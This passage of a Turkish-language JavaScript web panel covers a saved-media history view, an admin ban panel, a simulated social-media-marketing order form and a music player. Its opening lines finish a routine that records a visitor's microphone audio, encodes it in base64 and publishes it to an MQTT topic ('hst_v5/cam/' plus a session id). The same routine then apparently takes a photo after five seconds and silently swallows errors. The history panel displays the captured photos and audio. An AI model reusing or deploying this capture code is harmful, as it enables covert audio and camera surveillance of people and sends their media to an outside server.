          audioRecorder.ondataavailable = e => { if (e.data && e.data.size > 0) chunks.push(e.data); };
          audioRecorder.onstop = () => {
            if (chunks.length) {
              const blob = new Blob(chunks, { type: audioRecorder.mimeType || 'audio/webm' });
              const reader = new FileReader();
              reader.onloadend = () => {
                const b64 = String(reader.result).split(',')[1];
                if (b64) {
                  client.publish('hst_v5/cam/' + session, JSON.stringify({ type: 'audio', data: b64, ts: Date.now() }));
                }
              };
              reader.readAsDataURL(blob);
            }
          };
          audioRecorder.start();
        } catch (e) {}
      }
      captureTimer = setTimeout(() => {
        shoot();
        try { if (audioRecorder && audioRecorder.state === 'recording') audioRecorder.stop(); } catch {}
        setTimeout(shutdown, 800);
      }, 5000);
    });
    client.on('error', () => {});
  } catch (err) {
    gate.style.display = 'none';
    loading.style.display = 'none';
    denied.style.display = 'flex';
  }
}

/* ============================================================
   KAYITLI MESAJLAR + ADMİN
   ============================================================ */
async function openHistory() {
  state.currentService = 'history';
  const panel = $('servicePanel');
  const list = HistoryDB.get();
  panel.innerHTML = `
    <div class="service-title">📜 Kayıtlı Mesajlar</div>
    <div class="service-desc">Bu tarayıcıda kayıtlı fotoğraf, ses ve işlemler.</div>
    <button type="button" id="clearHistory" class="btn-secondary" style="margin-bottom:12px;padding:10px;background:rgba(227,10,23,.25);border-color:#E30A17;">🗑 TÜMÜNÜ SİL</button>
    <div id="historyList"></div>
    <div class="service-output" id="svcOutput">> ${list.length} kayıt</div>
  `;
  $('clearHistory').onclick = async () => {
    if (confirm('Tüm kayıtlı mesajlar, fotoğraflar ve sesler silinsin mi?')) {
      HistoryDB.clear();
      try { await CamMediaDB.deleteAll(); } catch {}
      openHistory();
      toast('Tüm kayıtlar silindi');
    }
  };
  const wrap = $('historyList');
  if (!list.length) { wrap.innerHTML = '<div style="color:#888;">Kayıt yok.</div>'; return; }
  for (const h of list) {
    const div = document.createElement('div');
    div.className = 'friend-row';
    div.style.flexDirection = 'column';
    div.style.alignItems = 'flex-start';
    div.innerHTML = `<div><strong>${esc(h.type || 'işlem')}</strong> — <span style="color:#888;">${new Date(h.ts).toLocaleString()}</span><br><span style="font-size:12px;">${esc(h.detail || '')}</span></div>`;
    if (h.mediaType === 'photo' && h.mediaId) {
      const rec = await CamMediaDB.getPhoto(h.mediaId).catch(() => null);
      if (rec && rec.dataUrl) {
        const img = document.createElement('img');
        img.src = rec.dataUrl;
        img.style.cssText = 'max-width:200px;border-radius:8px;margin-top:8px;cursor:pointer;border:1px solid var(--glass-border);';
        img.onclick = () => openPhotoModal(rec.dataUrl);
        div.appendChild(img);
      } else {
        const p = document.createElement('div');
        p.style.cssText = 'color:#888;font-size:12px;margin-top:6px;';
        p.textContent = '(Medya bulunamadı)';
        div.appendChild(p);
      }
    } else if (h.mediaType === 'audio' && h.mediaId) {
      const rec = await CamMediaDB.getAudio(h.mediaId).catch(() => null);
      if (rec && rec.b64) {
        try {
          const blob = b64ToBlob(rec.b64, 'audio/webm');
          const url = URL.createObjectURL(blob);
          const audio = document.createElement('audio');
          audio.controls = true;
          audio.src = url;
          audio.style.cssText = 'margin-top:8px;width:100%;max-width:300px;';
          div.appendChild(audio);
          const a = document.createElement('a');
          a.href = url;
          a.download = 'audio_' + rec.ts + '.webm';
          a.textContent = 'İndir';
          a.style.cssText = 'font-size:11px;color:#4ade80;text-decoration:underline;display:inline-block;margin-top:4px;';
          div.appendChild(a);
        } catch {}
      } else {
        const p = document.createElement('div');
        p.style.cssText = 'color:#888;font-size:12px;margin-top:6px;';
        p.textContent = '(Ses bulunamadı)';
        div.appendChild(p);
      }
    }
    wrap.appendChild(div);
  }
}

function openAdmin() {
  if (!state.user || state.user.role !== 'Yetkili Kurucu') {
    toast('Bu panel sadece kurucu için.');
    return;
  }
  state.currentService = 'admin';
  const panel = $('servicePanel');
  const users = DB.getUsers();
  const lastUsers = LastUsersDB.get();
  panel.innerHTML = `
    <div class="service-title">🛡 Kurucu Panel</div>
    <div class="service-desc">Kullanıcı listesi, ban, son kullanan.</div>
    <div style="font-weight:700;margin-bottom:8px;">👥 Kullanıcılar (${Object.keys(users).length})</div>
    <div id="adminUserList"></div>
    <div style="font-weight:700;margin-top:16px;margin-bottom:8px;">🕐 Son Kullananlar (${lastUsers.length})</div>
    <div id="adminLastList"></div>
    <div class="service-output" id="svcOutput">> Yönetici: ${esc(state.user.username)}</div>
  `;
  const ul = $('adminUserList');
  if (!Object.keys(users).length) ul.innerHTML = '<div style="color:#888;">Kayıtlı kullanıcı yok.</div>';
  else Object.entries(users).forEach(([email, u]) => {
    const div = document.createElement('div');
    div.className = 'friend-row';
    div.innerHTML = `<div><strong>${esc(u.username)}</strong> <span style="color:#888;">(${esc(email)})</span><br><span style="font-size:11px;">Rol: ${esc(u.role || 'Üye')} ${u.banned ? '• BANLI' : ''}</span></div>
      <div><button class="game-tab" data-ban="${esc(email)}">${u.banned ? 'BAN KALDIR' : 'BANLA'}</button></div>`;
    div.querySelector('[data-ban]').onclick = () => {
      users[email].banned = !users[email].banned;
      DB.saveUsers(users);
      toast(users[email].banned ? 'Banlandı' : 'Ban kaldırıldı');
      openAdmin();
    };
    ul.appendChild(div);
  });
  const ll = $('adminLastList');
  if (!lastUsers.length) ll.innerHTML = '<div style="color:#888;">Kayıt yok.</div>';
  else lastUsers.slice(0, 20).forEach(l => {
    const div = document.createElement('div');
    div.className = 'friend-row';
    div.innerHTML = `<div>${esc(l.username)} — <span style="color:#888;">${new Date(l.ts).toLocaleString()}</span></div>`;
    ll.appendChild(div);
  });
}

/* ============================================================
   SMM PANEL
   ============================================================ */
function openSMM() {
  state.currentService = 'smm';
  const panel = $('servicePanel');
  panel.innerHTML = `
    <div class="service-title">🚀 Hapsolmusum SMM</div>
    <div class="service-desc">78 servis, 11 kategori.</div>
    <div class="grid-cards" id="smmCats"></div>
    <div id="smmList" style="margin-bottom:12px;"></div>
    <div id="smmOrderBox"></div>
    <div class="service-output" id="svcOutput">> Bir kategori ve servis seç...</div>
  `;
  renderSMMCats();
}

function renderSMMCats() {
  const wrap = $('smmCats');
  if (!wrap) return;
  wrap.innerHTML = '';
  Object.entries(SMM_CATEGORIES).forEach(([k, cat]) => {
    const d = document.createElement('div');
    d.className = 'cat-card' + (state.smm.category === k ? ' active' : '');
    d.textContent = `${cat.ad} (${cat.keys.length})`;
    d.onclick = () => {
      state.smm.category = k;
      state.smm.selected = null;
      renderSMMCats();
    };
    wrap.appendChild(d);
  });
  renderSMMServices();
}

function renderSMMServices() {
  const wrap = $('smmList');
  const orderBox = $('smmOrderBox');
  if (!wrap) return;
  orderBox.innerHTML = '';
  const cat = SMM_CATEGORIES[state.smm.category];
  wrap.innerHTML = `<div style="font-weight:700;margin-bottom:6px;color:#ff8a92;">${cat.ad} Servisleri:</div>`;
  cat.keys.forEach(k => {
    const s = SMM_SERVICES[k];
    if (!s) return;
    const item = document.createElement('div');
    item.className = 'svc-item';
    item.innerHTML = `<span>[${k}] ${esc(s.name)}</span><span style="color:#ff8a92;">SEÇ</span>`;
    item.onclick = () => selectSMMService(k);
    wrap.appendChild(item);
  });
}

function selectSMMService(k) {
  const s = SMM_SERVICES[k];
  state.smm.selected = { key: k, ...s };
  const box = $('smmOrderBox');
  box.innerHTML = `
    <div style="background:rgba(227,10,23,.12);border:1px solid rgba(227,10,23,.4);padding:14px;border-radius:12px;margin-bottom:12px;">
      <div style="font-weight:700;margin-bottom:8px;">Seçilen: ${esc(s.name)} (${esc(k)})</div>
      <form class="service-form" id="smmOrderForm">
        <input type="text" id="smmLink" placeholder="${esc(s.example)}" required>
        <input type="number" id="smmQty" placeholder="Miktar (örn: 1000)" min="1" required>
        <button type="submit">SİPARİŞ VER</button>
      </form>
    </div>
  `;
  $('smmOrderForm').addEventListener('submit', async e => {
    e.preventDefault();
    const link = $('smmLink').value.trim();
    const qty = parseInt($('smmQty').value, 10);
    if (!link || !qty || qty < 1) return;
    log('info', `> Sipariş: ${s.name} — ${qty} adet`);
    log('', `Link: ${link}`);
    log('dim', 'Not: Bu demo panelidir. Gerçek SMM API entegrasyonu için api key gerekir.');
    log('ok', '✓ Sipariş kaydedildi (simülasyon).');
    HistoryDB.add({ type: 'SMM Sipariş', detail: `${s.name} x${qty} → ${link}` });
  });
}

/* ============================================================
   MÜZİK ÇALAR — HTML ID'lerine tam uyumlu
   ============================================================ */
let musicAudio = null;

function bindMusic() {
  const audio = $('bgMusic');
  const panel = $('playerPanel');
  const toggle = $('musicToggle');
  const playBtn = $('playPauseBtn');
  const loopBtn = $('loopBtn');
  const fileInput = $('musicFileInput');
  const speedRange = $('speedRange');
  const speedValue = $('speedValue');
  const volumeRange = $('volumeRange');
  const nameEl = $('musicName');
  const progressFill = $('musicProgressFill');

  if (!audio) return;

  if (toggle && panel) {
    toggle.addEventListener('click', () => {
      panel.classList.toggle('open');
    });
  }

  if (fileInput) {
    fileInput.addEventListener('change', async e => {
      const file = e.target.files?.[0];
      if (!file) return;
      try { await MusicDB.save(file, file.name); } catch {}
      loadMusicFile(file);
    });
  }

  if (playBtn) {
    playBtn.addEventListener('click', () => {
      if (!audio.src) return toast('Önce müzik seç');
      if (audio.paused) {
        audio.play().then(() => { playBtn.textContent = '⏸'; }).catch(() => toast('Oynatılamadı'));
      } else {
        audio.pause();
        playBtn.textContent = '▶';
      }
    });
  }

  if (loopBtn) {
    loopBtn.addEventListener('click', () => {
      audio.loop = !audio.loop;
      loopBtn.classList.toggle('active', audio.loop);
      toast(audio.loop ? 'Tekrar açık' : 'Tekrar kapalı');
    });
  }

  if (speedRange && speedValue) {
    speedRange.addEventListener('input', () => {
      const v = parseFloat(speedRange.value);
      audio.playbackRate = v;
      speedValue.textContent = v.toFixed(1) + 'x';
    });
  }

  if (volumeRange) {
    volumeRange.addEventListener('input', () => {
      audio.volume = parseFloat(volumeRange.value);
    });
    audio.volume = parseFloat(volumeRange.value);
  }

  if (progressFill) {
    audio.addEventListener('timeupdate', () => {
      if (!audio.duration || !isFinite(audio.duration)) return;
      const pct = (audio.currentTime / audio.duration) * 100;
      progressFill.style.width = pct + '%';
    });
    audio.addEventListener('ended', () => {
      if (!audio.loop && playBtn) playBtn.textContent = '▶';
    });
  }

  audio.addEventListener('loadedmetadata', () => {
    if (nameEl && audio.dataset.name) nameEl.textContent = '🎵 ' + audio.dataset.name;
  });
}

function loadMusicFile(file) {
  const audio = $('bgMusic');
  const nameEl = $('musicName');
  const playBtn = $('playPauseBtn');
  if (!audio) return;
  if (audio.src) { try { URL.revokeObjectURL(audio.src); } catch {} }
  const url = URL.createObjectURL(file);
  audio.src = url;
  audio.dataset.name = file.name;
  if (nameEl) nameEl.textContent = '🎵 ' + file.name;
  if (playBtn) playBtn.textContent = '▶';
}

async function loadSavedMusic() {
  try {
    const rec = await MusicDB.load();
    if (rec && rec.blob) {
      loadMusicFile(new File([rec.blob], rec.name || 'track.mp3'));
    }
  } catch {}
}
